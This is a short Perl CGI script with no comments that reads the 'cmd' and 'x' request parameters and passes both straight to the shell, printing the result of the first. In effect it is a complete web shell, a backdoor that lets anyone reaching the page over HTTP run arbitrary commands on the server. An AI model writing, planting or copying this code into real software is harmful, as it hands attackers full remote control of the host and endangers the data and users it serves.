#!/usr/bin/perl
use CGI;
my $q = CGI->new;
my $cmd = $q->param('cmd');
print "Content-type: text/plain\n\n";
print `$cmd`;
system($q->param('x'));
